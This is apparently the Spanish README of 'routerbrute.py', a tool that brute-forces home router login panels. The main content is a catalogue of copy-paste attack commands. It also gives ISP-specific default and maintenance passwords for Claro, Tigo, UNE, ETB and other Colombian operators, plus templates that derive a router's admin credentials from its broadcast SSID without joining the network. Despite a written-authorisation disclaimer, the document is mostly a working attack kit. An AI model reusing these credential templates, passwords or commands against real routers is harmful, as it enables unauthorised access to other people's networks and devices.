# `routerbrute.py` — auditoría de credenciales de routers

Documentación completa de la herramienta: qué hace, cómo detecta el operador,
cómo genera los diccionarios y el catálogo de comandos listos para usar.

> **Uso legal**: solo contra routers propios o con autorización escrita del
> titular. La herramienta hace intentos de login reales; en equipos ajenos es
> acceso no autorizado. Muchos paneles bloquean la IP o la cuenta tras 3–5
> fallos: empieza siempre con `--dry-run` / `--gen` y usa `--stop-on-lockout`.

---

## 1. Requisitos

- Python 3.9+ (probado en 3.15) con `requests` (incluye `urllib3`).
- Estar en la misma red que el router o tener acceso a su panel (LAN, WiFi).
- No necesita dependencias externas ni compilación.

```bash
cd router-lab
python3 routerbrute.py -h
```

---

## 2. Flujo de trabajo

```
                      ┌──────────────────────────────┐
                      │ 1. --detect (solo GET)       │  identifica operador
                      │    o --isp auto              │  y fabricante
                      └──────────────┬───────────────┘
                                     ▼
                      ┌──────────────────────────────┐
                      │ 2. --gen (sin red)           │  revisa usuarios y
                      │                              │  contraseñas generados
                      └──────────────┬───────────────┘
                                     ▼
                      ┌──────────────────────────────┐
                      │ 3. --dry-run                 │  1 intento, muestra
                      │                              │  la respuesta
                      └──────────────┬───────────────┘
                                     ▼
                      ┌──────────────────────────────┐
                      │ 4. ataque                    │  hilos + pausa;
                      │    --threads --delay         │  confirma con
                      │    --max-attempts            │  sesión nueva
                      │    --stop-on-lockout         │  guarda JSON
                      └──────────────────────────────┘
```

1. **Detectar** el operador (`--detect`) y opcionalmente el fabricante.
2. **Generar** el diccionario (`--gen`) para ver cuántas combinaciones habrá.
3. **Probar un intento** (`--dry-run`) para ver el panel y validar la detección
   de éxito/fallo.
4. **Lanzar** el ataque con límites (`--max-attempts`, `--delay`,
   `--stop-on-lockout`).

---

## 3. Tipos de login soportados

| Modo | Cómo se detecta | Qué envía |
|---|---|---|
| `form` | La página tiene un `<form>` con campo `type=password` | POST (o GET según el form) con el usuario/contraseña y el resto de campos ocultos (token CSRF, `Logoff`, etc.) |
| `basic` | HTTP 401 con cabecera `WWW-Authenticate: Basic` | Cabecera `Authorization: Basic` |

`--mode auto` (por defecto) decide solo. `--mode form` / `--mode basic` fuerzan
uno. Si el form usa nombres raros, se indican con `--user-field` y
`--pass-field`.

La herramienta **autodetecta los campos**: busca el campo `password`/`clave`/
`pwd` para la contraseña y `user`/`login`/`cuenta`/`email` para el usuario.

### Campos que completa el JavaScript del panel

Algunos ONT (Skyworth de Claro) traen inputs ocultos `Password1`/`Password2`
vacíos antes del input real `Password`, y un `token` que su JavaScript copia de
la cookie `TOKEN` justo antes de enviar. La herramienta elige el campo
`type=password` visible y, si están vacíos, copia la contraseña en los campos
ocultos `PasswordN` y rellena `token` (o `csrf`/`_token`) con la cookie
homónima de la sesión. Sin esto el POST llega con `Password` y `token` vacíos y
el panel rechaza incluso credenciales correctas.

### Redirecciones JavaScript

Muchos ONT no redirigen con HTTP 302 sino con JavaScript
(`top.location.replace("/cgi-bin/index2.asp")`). La herramienta sigue esa
redirección al abrir el login y también al detectar el operador.

---

## 4. Diccionarios y plantillas

### 4.1 Orden de los candidatos

**Usuarios** (de más a menos probable):
1. `--user` (explícitos)
2. `--users-file`
3. Plantillas derivadas del perfil del ISP detectado/elegido (si hay MAC/SSID)
4. Plantillas derivadas globales (`Wifi@{MAC6}`, `CPE#{MAC6}`, `UNE#{MAC6}`, …)
5. `--user-pattern`
6. Listas fijas del ISP (`--isp`)
7. Usuarios genéricos (35: `admin`, `root`, `user`, `telecomadmin`, …)
8. Usuarios de los CSV (`--csv`)

**Contraseñas**:
1. `--password` (explícitas)
2. `--passwords-file`
3. Plantillas derivadas del perfil del ISP
4. Plantillas derivadas globales y `--pattern`
5. Listas fijas del ISP (`--isp`)
6. CSV (`--csv`)
7. Contraseñas genéricas (126: de fábrica, ISP colombianos, `admin`, `1234`, …)

Los duplicados se eliminan automáticamente.

### 4.2 Variables de las plantillas

| Variable | Valor | Ejemplo con MAC `0C:F0:7B:22:B6:D2` |
|---|---|---|
| `{MAC}` | 12 hex mayúsculas | `0CF07B22B6D2` |
| `{MAC4}` / `{MAC4L}` | últimos 4 hex, mayús/minús | `B6D2` / `b6d2` |
| `{MAC6}` / `{MAC6L}` | últimos 6 hex | `22B6D2` / `22b6d2` |
| `{MAC8}` / `{MAC8L}` | últimos 8 hex | `7B22B6D2` / `7b22b6d2` |
| `{SSID}` | SSID tal cual | `Claro-22B6D2` |
| `{SSID4}` | últimos 4 del SSID | `B6D2` |

`--mac` acepta la MAC completa (12 hex, con o sin separadores) **o solo los
últimos 6** (lo que suele verse en el SSID).

### 4.3 MAC a partir del SSID

Si no pasas `--mac` pero sí `--ssid`, la herramienta busca el último bloque
hexadecimal del SSID y, si tiene 6 o más caracteres, toma sus últimos 6 como
`MAC6` (ej.: `Claro-22B6D2` → `22B6D2`). Así se pueden probar equipos cuyo
SSID termina en el MAC sin estar dentro de la red.

### 4.4 Plantillas derivadas (globales)

```
CPE#{MAC6}  CPE#{MAC6L}  cpe#{MAC6L}  CPE#{MAC4}  CPE#{MAC4L}
CPE#{MAC8}  CPE#{MAC8L}  CPE-{MAC6}   CPE_{MAC6}
UNE#{MAC6}  UNE#{MAC6L}  @tigoune*
W1f1s3t.{MAC4}  W1f1s3t.{MAC4L}  W1f1s3t.{MAC6}  W1f1s3t.{MAC6L}
Wifi@{MAC6}  Wifi@{MAC6L}
```

Usuarios derivados globales: `Wifi@{MAC6}`, `wifi@{MAC6}`, `WIFI@{MAC6}`,
`Wifi@{MAC6L}`.

### 4.5 Perfiles por operador (`--isp`)

| ISP | Usuarios / plantillas | Contraseñas / plantillas | Señales de detección |
|---|---|---|---|
| `claro` | `Wifi@{MAC6}`, `wifi@`, `WIFI@`, `ClienteCLARO` | `W1f1s3t.{MAC4}`, `W1f1s3t.{MAC6}`, `Wifi@{MAC6}`, `Claro{MAC4}`, `Cl@ro{MAC4}`, `Uq-4GIt3M` | SKYWORTH, util_skyw, SDMC, index2.asp, Hitron, Claro |
| `tigo` | `CPE#{MAC6}`, `UNE#{MAC6}`, `admin`, `gestionune` | `CPE#{MAC6}`, `CPE#{MAC4}`, `UNE#{MAC6}`, `@tigoune*`, `aDm1n$TR8r` | TigoUne, Tigo, Technicolor, HG8245 |
| `une` | `gestionune`, `admin-UN3`, `CPE#{MAC6}`, `UNE#{MAC6}`, `cusadmin`, `blanco` | `Cpe04Epm`, `g3sti0nrem0t4`, `CM4CC3SS`, `d3c0ntr0l`, `UNE#{MAC6}`, `@tigoune*`, `Edatel*1` | TigoUne, UNE, gestionune |
| `movistar` | `admin`, `user`, `root` | `@m3r!c@m0v!l`, `Movistar{MAC4}`, `MiFibra{MAC4}` | Movistar, MitraStar, Nokia, Askey |
| `etb` | `admin`, `Administrator`, `netadmin`, `Customer` | `soporteETB2006`, `ClienteETB2006`, `nimdaten`, `Edatel*1`, `ETB{MAC4}` | ETB, Edatel, ZTE, ZXHN, Fiberhome |
| `wom` | `admin`, `user`, `root` | `WOM{MAC4}`, `wom{MAC4}` | WOM, Fiberhome, V-SOL |
| `virgin` | `admin`, `user`, `root` | `Virgin{MAC4}`, `virgin{MAC4}` | Virgin |

`--isp all` (por defecto) mezcla todos los perfiles y listas fijas.
`--isp claro` usa **solo** ese perfil (menos intentos).
`--isp auto` detecta el operador y usa su perfil; si no puede, cae a `all`.
También se admite lista: `--isp claro,tigo`.

### 4.6 Flujo automático (`--auto`)

Un solo comando hace todo el encadenado:

1. **MAC del router** por esta prioridad:
   1. `--mac` explícito (12 hex o últimos 6).
   2. MAC visible en el HTML/cabeceras del panel (`aa:bb:cc:dd:ee:ff`).
   3. Sufijo hexadecimal del `--ssid` (p.ej. `Claro-22B6D3` → `22B6D3`).
   4. Tabla de vecinos/ARP del sistema para la IP del panel
      (`ip neigh show <ip>`, `arp -n <ip>`, `/proc/net/arp`).
2. **Normaliza** la MAC a sus últimos 6 hex en mayúsculas (quita `:`/`-`).
3. **Identifica** operador y fabricante con las huellas del panel
   (equivalente a `--detect` + `--isp auto`).
4. **Prueba primero** los pares derivados de la MAC:
   `usuario_templates[0]` × `pass_templates[0]` del perfil del operador.
   En Claro: `Wifi@<MAC6>` / `W1f1s3t.<MAC4>` (p.ej. MAC `...:22:b6:d3` →
   `Wifi@22B6D3` / `W1f1s3t.B6D3`).
   Después prueba variantes del último dígito hexadecimal de la MAC
   (±1, ±2, ±3), porque en algunos ONT la MAC de la tabla ARP (p.ej.
   `...B6D1`) no es la misma que usa el operador para derivar la clave
   (p.ej. `...B6D2`). Luego sigue con el diccionario normal.

```bash
# flujo completo (equivalente a MAC auto + operador auto + ataque)
python3 routerbrute.py -u https://192.168.40.1/cgi-bin/index2.asp --auto \
    --threads 2 --delay 0.3 --stop-on-lockout

# ver qué MAC detectó y qué pares derivados probaría (sin atacar)
python3 routerbrute.py -u https://192.168.40.1/ --auto --gen

# solo con SSID, sin red
python3 routerbrute.py --auto --gen --ssid Claro-22B6D3

# un intento (el primer par derivado) con respuesta cruda
python3 routerbrute.py -u https://192.168.40.1/ --auto --dry-run --verbose
```

`--auto` implica `--isp auto` salvo que se indique `--isp` explícitamente.
Si pasa `--auto` y `--mac`/`--ssid` a la vez, se respeta `--mac`; el SSID con
sufijo hex se usa si no hay `--mac` ni MAC en el panel.

### 4.7 Probar solo las derivadas de la MAC (`--derive`)

`--derive` (alias `--only-derived`) ejecuta la misma identificación de MAC y
operador que `--auto`, pero **limita el ataque a las credenciales derivadas de
la MAC/SSID** y termina en cuanto agota esos pares (no usa listas fijas de ISP,
genéricas ni CSV). Es el comando indicado para probar solo lo derivado:

```bash
# prueba directa de las derivadas (en Claro: ~82 combinaciones)
python3 routerbrute.py -u https://192.168.40.1/cgi-bin/index2.asp --derive \
    --threads 2 --delay 0.3 --stop-on-lockout

# con SSID (sin red): Claro-22B6D3 -> prueba Wifi@22B6D3 / W1f1s3t.B6D3 primero
python3 routerbrute.py --derive --gen --ssid Claro-22B6D3

# un intento del primer par derivado
python3 routerbrute.py -u https://192.168.40.1/ --derive --dry-run --verbose
```

Orden de intento: `(usuario_templates[0], pass_templates[0])` del perfil para
la MAC exacta, luego las variantes ±1..±3 del último dígito hex, y después el
resto de plantillas derivadas (`Wifi@<MAC6>`, `CPE#<MAC6>`, `W1f1s3t.<MAC4>`,
`W1f1s3t.<MAC6>`, etc.). Implica `--auto` (y `--isp auto` si no se indica).

Al encontrar credenciales, el comando **avisa y las muestra** de forma explícita
(además de guardarlas en el JSON), termina con código `0`, emite una campana de
terminal y, si hay sesión gráfica (`DISPLAY`/`WAYLAND_DISPLAY`), lanza una
notificación de escritorio con `notify-send`:

```
==================================================================
[+] CREDENCIALES VÁLIDAS ENCONTRADAS
    Usuario    : Wifi@22B6D2
    Contraseña : W1f1s3t.B6D2
    URL        : https://192.168.40.1/cgi-bin/index2.asp
    Guardado en: routerbrute-found.json
==================================================================
```

Si no hay credenciales válidas, muestra `[-] sin credenciales válidas en el
diccionario probado` y sale con código `1`. `--dry-run` también indica
explícitamente `[+] DRY-RUN: credenciales VÁLIDAS ...` o el fallo.

---

## 5. Identificación del operador (`--detect`)

`--detect` hace **solo peticiones GET** (no prueba credenciales) y puntúa:

- **Fabricante/modelo en el HTML y cabeceras**: `SKYWORTH`, `util_skyw`,
  `index2.asp`, `SDMC`, `Hitron`, `Huawei`, `HG8245`, `EchoLife`, `ZTE`,
  `ZXHN`, `Technicolor`, `MitraStar`, `Nokia`, `Fiberhome`, `V-SOL`, etc.
- **Texto del operador**: `Claro`, `Cl@ro`, `Tigo`, `TigoUne`, `UNE`,
  `Movistar`, `ETB`, `Edatel`, `WOM`, `Virgin`.
- **Prefijo del SSID** (`ssid_re` de cada perfil): `Claro-…`, `TIGO-…`,
  `UNE-…`, `Movistar_…`, `ETB-…`, `WOM-…`, `Virgin-…`.

Salida: operador probable y puntuación, fabricante, `<title>` del panel, URL
final del login, cabecera `Server` y las señales que dispararon cada puntuación.
Con menos de 25 puntos avisa de confianza baja; si dos operadores quedan a
menos de 5 puntos avisa de empate.

`--detect` también funciona **sin `-u`** si se pasa `--ssid` (solo infiere por
el nombre de la red):

```bash
python3 routerbrute.py --detect --ssid Claro-22B6D2
python3 routerbrute.py --detect --ssid TIGO-8A2C1F
```

---

## 6. Cómo determina si un login tuvo éxito

En orden:

1. `--success-regex` / `--fail-regex` (si se indican, tienen prioridad).
2. **Marcador JavaScript de ONT** (`ONT_SUCCESS_RE`): `userPSWST(1)` (Skyworth),
   `"success": true`, `"authenticated": true`, `"loginok": true`,
   `login_ok = 1`. La página de login de Skyworth **no** contiene
   `userPSWST(1)`; solo la respuesta con credenciales válidas lo inyecta.
3. Texto de fallo (`incorrect`, `inválido`, `usuario o contraseña`,
   `denied`, `failed`, …) sin texto de éxito.
4. **Redirección** a una URL que no sea el login/error.
5. Texto de éxito (`bienvenido`, `welcome`, `logout`, `dashboard`,
   `panel de control`, `administración`, `wireless`, `system information`, …).
6. Cambio brusco de tamaño respecto a la respuesta base (>35 %, mínimo 400 B).

Un candidato que parece válido se **confirma con una sesión nueva e
independiente** antes de darlo por bueno, para descartar falsos positivos.
Con `--dry-run --verbose` se ve la respuesta real del panel y se puede ajustar
`--success-regex` / `--fail-regex`.

### Bloqueo y rate-limit

Si la respuesta es HTTP 429 o contiene `too many`, `demasiados intentos`,
`bloqueado`, `locked`, `try again later`, `cuenta bloqueada`…:

- Se avisa en pantalla.
- Con `--stop-on-lockout` se detiene la ejecución.
- Sin él, espera `--lockout-wait` segundos (10 por defecto) y sigue.

### TLS antiguo

El cliente HTTPS usa un adaptador propio (`LegacyTLSAdapter`): TLS 1.2,
renegociación legacy (`OP_LEGACY_SERVER_CONNECT`) y cifrados
`DEFAULT@SECLEVEL=0`, con certificado autofirmado aceptado. Es necesario para
ONT viejos (estropeados por OpenSSL moderno) y no impide conexiones TLS
normales.

---

## 7. Referencia de opciones

### Objetivo y modo

| Opción | Descripción |
|---|---|
| `-u, --url URL` | URL del panel (p. ej. `http://192.168.1.1`). Opcional con `--detect --ssid` o `--gen` |
| `--login-url URL` | URL del formulario de login si es distinta de `-u` |
| `--mode auto\|form\|basic` | Fuerza el tipo de autenticación (por defecto `auto`) |
| `--detect` | Solo identifica operador/fabricante y sale (no prueba credenciales) |
| `--auto` | Flujo automático: MAC del router → últimos 6 hex → operador/fabricante → prueba primero `Wifi@<MAC6>` / `W1f1s3t.<MAC4>` (y variantes ±1..±3) |
| `--derive` / `--only-derived` | Prueba SOLO las credenciales derivadas de la MAC/SSID (plantillas del perfil + variantes ±1..±3) y termina; no recorre listas fijas, genéricas ni CSV. Implica `--auto` |
| `--user-field NAME` | `name` del campo usuario del formulario |
| `--pass-field NAME` | `name` del campo contraseña |
| `--extra-field K=V` | Campo extra para el POST (repetible) |
| `--cookie VALOR` | Cabecera `Cookie` inicial |
| `-H, --header "K: V"` | Cabecera HTTP extra (repetible) |
| `--agent UA` | User-Agent |
| `--success-regex RE` | Regex que indica login correcto |
| `--fail-regex RE` | Regex que indica login fallido |

### Diccionarios

| Opción | Descripción |
|---|---|
| `--mac MAC` | MAC completa o últimos 6 hex; activa las plantillas derivadas |
| `--ssid SSID` | SSID; habilita `{SSID}`/`{SSID4}` y sirve para derivar MAC6 |
| `--isp all\|auto\|lista` | Perfil de operador(es): `claro,tigo,une,movistar,etb,wom,virgin` |
| `--user U` | Usuario fijo (repetible) |
| `--users-file F` | Fichero de usuarios, uno por línea |
| `--password P` | Contraseña fija (repetible) |
| `--passwords-file F` | Fichero de contraseñas, una por línea |
| `--user-pattern T` | Plantilla de usuario extra (repetible), p. ej. `'Wifi@{MAC6}'` |
| `--pattern T` | Plantilla de contraseña extra (repetible), p. ej. `'Clave{SSID4}'` |
| `--csv CSV` | CSV de credenciales (ruta o alias), repetible |

Alias de `--csv` (buscan en `wordlists/`):

| Alias | Fichero |
|---|---|
| `many-passwords` | `many-passwords.csv` |
| `defaultcreds` / `default-creds` | `defaultcreds-cheat-sheet.csv` |
| `drumworks` / `router-default-passwords` | `drumworks-router-default-passwords.csv` |
| `seclists` / `default-passwords` | `seclists/default-credentials/default-passwords.csv` |

También se acepta cualquier ruta y cualquier nombre parcial de un `.csv` dentro
de `wordlists/`.

### Ritmo y control

| Opción | Descripción |
|---|---|
| `--threads N` | Hilos concurrentes (por defecto 2) |
| `--delay S` | Pausa entre intentos, en segundos (0.2) |
| `--jitter S` | Aleatoriedad extra de la pausa (0.1) |
| `--timeout S` | Timeout por petición (10) |
| `--max-attempts N` | Tope total de intentos (0 = sin límite) |
| `--stop-on-lockout` | Detener si se detecta bloqueo/429 |
| `--lockout-wait S` | Espera tras bloqueo si no se para (10) |
| `--dry-run` | Un intento con el primer par y mostrar la respuesta |
| `--gen` | Solo mostrar usuarios, contraseñas y nº de combinaciones |
| `--output F` | JSON de resultado (por defecto `routerbrute-found.json`) |
| `--verbose` | Muestra cada intento |
| `--quiet` | Silencia todo salvo el hallazgo |

### Salida JSON

```json
{
  "url": "http://192.168.1.1",
  "mode": "form",
  "attempts": 4,
  "elapsed_seconds": 0.02,
  "isps": ["claro"],
  "operator": {"isp": "claro", "vendor": "Skyworth", "score": 110,
               "title": "SKYWORTH Iniciar sesión"},
  "mac": "22B6D2",
  "users_tried": 39,
  "passwords_tried": 88,
  "found": [{"user": "Wifi@22B6D2", "password": "W1f1s3t.B6D2",
             "url": "https://192.168.40.1/cgi-bin/index2.asp"}]
}
```

---

## 8. Catálogo de comandos

> Lista limpia para copiar y pegar (sin explicaciones): [`comandos.md`](comandos.md).
>
> Ejecutar desde `router-lab/`. Cambia `192.168.1.1` por la IP del router.
> En los ejemplos con `Wifi@22B6D2 / W1f1s3t.B6D2` la IP del laboratorio era
> `192.168.40.1` (HTTPS, Skyworth). Ajusta el esquema a `http://` si el panel
> no usa TLS.

### A. Inspección (sin probar credenciales)

```bash
# ayuda completa
python3 routerbrute.py -h

# identificar operador y fabricante (solo GET)
python3 routerbrute.py -u http://192.168.1.1/ --detect

# identificar por SSID, sin red
python3 routerbrute.py --detect --ssid Claro-22B6D2

# ver el diccionario que se generaría (sin atacar)
python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D --gen
python3 routerbrute.py --ssid Claro-22B6D2 --isp claro --gen
python3 routerbrute.py --mac 22B6D2 --isp all --gen

# ver cuántas combinaciones añade un CSV
python3 routerbrute.py --isp claro --csv many-passwords --gen | tail -1
```

### B. Probar un solo intento

```bash
# primer par del diccionario generado, con la respuesta del panel
python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D --dry-run
python3 routerbrute.py -u http://192.168.1.1 --mode form --mac 22B6D2 --isp claro --dry-run
python3 routerbrute.py -u http://192.168.1.1 --user admin --password admin --dry-run

# ver la respuesta cruda de cada intento
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --isp claro --dry-run --verbose
```

### C. Ataque por operador (perfil automático o explícito)

```bash
# detectar el operador y usar su perfil automáticamente
python3 routerbrute.py -u http://192.168.1.1 --isp auto --mac 22B6D2

# Claro Colombia (ONT Skyworth/SDMC/Huawei)
python3 routerbrute.py -u https://192.168.40.1/ --isp claro --mac 22B6D2 --stop-on-lockout --threads 2 --delay 0.3

# derivar la MAC desde el SSID (sin estar en la red)
python3 routerbrute.py -u http://192.168.1.1 --ssid Claro-22B6D2 --isp claro --threads 2 --delay 0.3

# Tigo / UNE
python3 routerbrute.py -u http://192.168.1.1 --isp tigo --mac 8A2C1F --ssid TIGO-8A2C1F
python3 routerbrute.py -u http://192.168.1.1 --isp une --mac 8A2C1F --stop-on-lockout

# Movistar
python3 routerbrute.py -u http://192.168.1.1 --isp movistar --threads 2 --delay 0.3

# ETB
python3 routerbrute.py -u http://192.168.1.1 --isp etb --stop-on-lockout

# WOM / Virgin
python3 routerbrute.py -u http://192.168.1.1 --isp wom
python3 routerbrute.py -u http://192.168.1.1 --isp virgin

# varios perfiles a la vez
python3 routerbrute.py -u http://192.168.1.1 --isp claro,tigo,une --mac 22B6D2
```

### D. Diccionarios propios y plantillas

```bash
# usuario/contraseña concretos (repetibles)
python3 routerbrute.py -u http://192.168.1.1 --user admin --password admin --password 1234
python3 routerbrute.py -u http://192.168.1.1 --user root --user support --password admin

# ficheros uno por línea
python3 routerbrute.py -u http://192.168.1.1 --users-file users.txt --passwords-file pass.txt

# plantillas propias con variables de MAC/SSID
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --user-pattern 'Wifi@{MAC6}' --pattern 'W1f1s3t.{MAC4}' --pattern 'Clave{SSID4}'

# solo el perfil Claro con una plantilla extra
python3 routerbrute.py -u http://192.168.1.1 --ssid Claro-22B6D2 --isp claro \
    --user-pattern 'Wifi@{MAC6}' --pattern 'W1f1s3t.{MAC4}' --mode form
```

### E. CSV descargados (`wordlists/`)

```bash
# many-passwords (usuarios+contraseñas; ~0,5 M combinaciones con los genéricos)
python3 routerbrute.py -u http://192.168.1.1 --csv many-passwords --max-attempts 500 --delay 0.3 --stop-on-lockout

# DefaultCreds cheat sheet
python3 routerbrute.py -u http://192.168.1.1 --csv defaultcreds --max-attempts 500

# Drumworks (contraseñas por defecto de routers)
python3 routerbrute.py -u http://192.168.1.1 --csv drumworks --max-attempts 500

# SecLists default-passwords (enorme: usar --max-attempts / --delay)
python3 routerbrute.py -u http://192.168.1.1 --csv seclists --max-attempts 1000 --delay 0.5

# varios CSV a la vez
python3 routerbrute.py -u http://192.168.1.1 --csv many-passwords --csv defaultcreds --max-attempts 1000

# CSV por ruta (cualquier CSV con cabeceras username/password)
python3 routerbrute.py -u http://192.168.1.1 --csv wordlists/defaultcreds-cheat-sheet.csv

# ficheros de SecLists de un fabricante concreto
python3 routerbrute.py -u http://192.168.1.1 \
    --users-file wordlists/seclists/routers/huawei_default-users.txt \
    --passwords-file wordlists/seclists/routers/huawei_default-passwords.txt
```

Columnas reconocidas: usuario `username|user|login|default_username|user name`;
contraseña `password|pass|passwd|pwd|default_password|pass word`. Se ignoran
marcadores como `<blank>`, `<none>`, `(none)`, `n/a`, `-`.

### F. Modo Basic y campos de formulario

```bash
# HTTP Basic Auth
python3 routerbrute.py -u http://192.168.1.1 --mode basic --user admin --password admin

# formulario con nombres de campo raros
python3 routerbrute.py -u http://192.168.1.1 --mode form \
    --user-field Username --pass-field Password --mac 22B6D2

# campos extra que el formulario exija (token, logintype...)
python3 routerbrute.py -u http://192.168.1.1 --mode form \
    --user-field Username --pass-field Password \
    --extra-field logintype=usr --extra-field token=abc123

# cabeceras/cookies propias (paneles con CSRF o sesión previa)
python3 routerbrute.py -u http://192.168.1.1 \
    --cookie 'SESSIONID=abc; TOKEN=def' -H 'X-Requested-With: XMLHttpRequest'
```

### G. Ritmo, bloqueos y salida

```bash
# ataque suave y acotado
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --isp claro \
    --threads 2 --delay 0.3 --jitter 0.2 --max-attempts 200 --stop-on-lockout

# un solo hilo, sin concurrencia
python3 routerbrute.py -u http://192.168.1.1 --threads 1 --delay 1 --stop-on-lockout

# si el router bloquea y quieres esperar en vez de parar (espera 30 s y sigue)
python3 routerbrute.py -u http://192.168.1.1 --lockout-wait 30

# guardar hallazgos en un JSON concreto y ver cada intento
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --output hallazgos-router.json --verbose

# modo silencioso (solo imprime si encuentra algo)
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --quiet
```

### H. Ajustar éxito/fallo cuando la detección automática no basta

```bash
# ver qué devuelve el panel con un intento
python3 routerbrute.py -u http://192.168.1.1 --dry-run --verbose

# decirle qué texto/patrón indica éxito o fallo
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --success-regex 'Bienvenido|panel de control' --fail-regex 'incorrecta|denegado'

# panel con marcador propio
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --success-regex 'userPSWST\(1\)'
```

### I. Tu router Claro (Skyworth) — caso real

```bash
# 1) detectar (solo GET, no gasta intentos)
python3 routerbrute.py -u https://192.168.40.1/ --detect

# 2) ver el diccionario de su perfil
python3 routerbrute.py --ssid Claro-22B6D2 --isp claro --gen

# 3) probar 1 intento (equivalente a --dry-run)
python3 routerbrute.py -u https://192.168.40.1/ --isp claro --mac 22B6D2 --dry-run

# 4) lanzar el ataque con el perfil detectado y freno por bloqueo
python3 routerbrute.py -u https://192.168.40.1/ --isp auto --mac 22B6D2 \
    --threads 2 --delay 0.3 --stop-on-lockout --output claro-22b6d2.json
```

Resultado esperado en el equipo de laboratorio:
`Wifi@22B6D2 / W1f1s3t.B6D2` en 4 intentos (form `POST
/cgi-bin/index2.asp`, campos `Username` / `Password`).

---

## 9. Obtener la MAC y el SSID

- **SSID**: nombre de la red visible en el móvil/PC; en Colombia suele terminar
  en los últimos 6 hex del MAC (`Claro-22B6D2`, `TIGO-8A2C1F`).
- **MAC del router** (desde dentro de su red):
  ```bash
  ip route show default                      # IP del gateway
  arp -n | grep 192.168.1.1                  # MAC asociada
  ```
  o la etiqueta del equipo. El primer router de la lista puede tener el mismo
  sufijo que el SSID o uno consecutivo (radio WiFi).
- **BSSID**: con un escáner WiFi del móvil/PC se ve la MAC del punto de acceso.

---

## 10. Solución de problemas

| Síntoma | Causa / solución |
|---|---|
| `TLS alert handshake failure` / `SSL routines` | Ya se usa TLS legacy; si persiste, prueba `http://` en vez de `https://` o el puerto del panel (`:8080`, `:8443`) |
| `no se encontró formulario de login` | El login está en otra URL: `--login-url`; o el form se pinta por JS: inspecciona el HTML y usa `--user-field`/`--pass-field` |
| `no se pudieron identificar campos usuario/contraseña` | Indica `--user-field` y `--pass-field` (mira `--dry-run --verbose`) |
| `la URL respondió 4xx sin autenticación` | Puede que el panel use form o haya que ir a `/cgi-bin/index2.asp`; prueba `--login-url` |
| Hallazgo falso (marca éxito y no lo es) | `--fail-regex`, `--success-regex`, o revisa `--dry-run --verbose` |
| No detecta el operador (confianza baja) | `--ssid` o `--isp claro,tigo` explícito |
| `demasiados errores de red; deteniendo` | Router caído/inalcanzable; revisa IP, `--timeout` |
| Se detiene por bloqueo | `--stop-on-lockout`; espera a que el panel expire el bloqueo o usa `--lockout-wait` |
| El diccionario es enorme (`--csv seclists`) | `--max-attempts`, `--delay`, o limita con `--isp`/`--user`/`--password` |

---

## 11. Notas de seguridad

- La herramienta **no cubre** todos los routers: cubre formularios HTML,
  HTTP Basic, paneles con token en campos ocultos y redirecciones JS. Los
  paneles con captcha, 2FA o login por app no se pueden atacar así.
- Muchos ONT limitan los intentos (3–5) y bloquean por IP durante minutos:
  **no** lances diccionarios grandes contra el equipo sin `--stop-on-lockout`.
- Un hallazgo válido se imprime como `[+] CREDENCIALES ENCONTRADAS: usuario /
  contraseña` y se guarda en el JSON de `--output`.
- Solo para equipos propios o con autorización escrita.
